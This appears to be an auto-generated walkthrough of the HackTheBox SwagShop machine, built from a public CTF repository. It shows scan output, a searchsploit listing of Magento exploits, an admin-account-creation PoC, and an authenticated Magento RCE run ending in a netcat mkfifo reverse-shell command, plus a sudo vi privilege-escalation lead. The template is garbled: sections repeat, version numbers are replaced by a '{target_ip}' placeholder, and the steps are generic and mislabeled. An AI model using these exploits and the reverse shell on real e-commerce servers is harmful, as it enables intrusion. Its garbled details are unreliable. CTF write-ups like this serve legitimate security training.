# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F166A2061915164F`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/SwagShop/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/SwagShop/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon page check To be honest, in this place, nothing useful for us. So I would try to get the exploits and try them to hope they gonna worked. Then we can login successfully into http://{target_ip}/index.php/admin And we can also get the version Magento ver. {target_ip} from the bottom of this page. Magento CE < {target_ip} - (Authenticated) Remote Code | php/webapps/37811.py seems like a good choice for us. In this place, because of python2, the exploit script seems like not valid or good here. So i prefer another one https://github.com/Hackhoven/Magento-RCE.git In this place, I could not find any configurations.

## Concept

1,Recon page check To be honest, in this place, nothing useful for us. So I would try to get the exploits and try them to hope they gonna worked. Then we can login successfully into http://{target_ip}/index.php/admin And we can also get the version Magento ver. {target_ip} from the bottom of this page. Magento CE < {target_ip} - (Authenticated) Remote Code | php/webapps/37811.py seems like a good choice for us. In this place, because of python2, the exploit script seems like not valid or good here. So i prefer another one https://github.com/Hackhoven/Magento-RCE.git In this place, I could not find any configurations.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 b6:55:2b:d2:4e:8f:a3:81:72:61:37:9a:12:f6:24:ec (RSA)
|   256 2e:30:00:7a:92:f0:89:30:59:c1:77:56:ad:51:c0:ba (ECDSA)
|_  256 4c:50:d5:f2:70:c5:fd:c4:b2:f0:bc:42:20:32:64:34 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Did not follow redirect to http://swagshop.htb/
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
/media                (Status: 301) [Size: 312] [--> http://swagshop.htb/media/]
/includes             (Status: 301) [Size: 315] [--> http://swagshop.htb/includes/]
/lib                  (Status: 301) [Size: 310] [--> http://swagshop.htb/lib/]
/app                  (Status: 301) [Size: 310] [--> http://swagshop.htb/app/]
/js                   (Status: 301) [Size: 309] [--> http://swagshop.htb/js/]
/shell                (Status: 301) [Size: 312] [--> http://swagshop.htb/shell/]
/skin                 (Status: 301) [Size: 311] [--> http://swagshop.htb/skin/]
/var                  (Status: 301) [Size: 310] [--> http://swagshop.htb/var/]
/errors               (Status: 301) [Size: 313] [--> http://swagshop.htb/errors/]
/mage                 (Status: 200) [Size: 1319]
/server-status        (Status: 403) [Size: 277]
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** python2 poc.py {target_ip}                                                             
WORKED
Check http://{target_ip}/admin with creds ypwq:123

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
searchsploit Magento          
---------------------------------------------------- ---------------------------------
 Exploit Title                                      |  Path
---------------------------------------------------- ---------------------------------
eBay Magento {target_ip} - PHP FPM XML eXternal Entity  | php/webapps/38573.txt
eBay Magento CE {target_ip} - Unrestricted Cron Script  | php/webapps/38651.txt
Magento 1.2 - '/app/code/core/Mage/Admin/Model/Sess | php/webapps/32808.txt
Magento 1.2 - '/app/code/core/Mage/Adminhtml/contro | php/webapps/32809.txt
Magento 1.2 - 'downloader/index.php' Cross-Site Scr | php/webapps/32810.txt
Magento < 2.0.6 - Arbitrary Unserialize / Arbitrary | php/webapps/39838.php
Magento CE < {target_ip} - (Authenticated) Remote Code  | php/webapps/37811.py
Magento eCommerce - Local File Disclosure           | php/webapps/19793.txt
Magento eCommerce - Remote Code Execution           | xml/webapps/37977.py
Magento eCommerce CE v2.3.5-p2 - Blind SQLi         | php/webapps/50896.txt
Magento Server MAGMI Plugin - Multiple Vulnerabilit | php/webapps/35996.txt
Magento Server MAGMI Plugin 0.7.17a - Remote File I | php/webapps/35052.txt
Magento ver. 2.4.6 - XSLT

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
python3 magento-rce-exploit.py http://swagshop.htb/index.php/admin/ whoami
Form name: None
Control name: form_key
Control name: login[username]
Control name: dummy
Control name: login[password]
Control name: None
www-data

So the rce payload would be
python3 magento-rce-exploit.py 'http://swagshop.htb/index.php/admin' "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 443 >/tmp/f"
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
sudo -l
Matching Defaults entries for www-data on swagshop:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on swagshop:
    (root) NOPASSWD: /usr/bin/vi /var/www/html/*

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/SwagShop/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/SwagShop/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
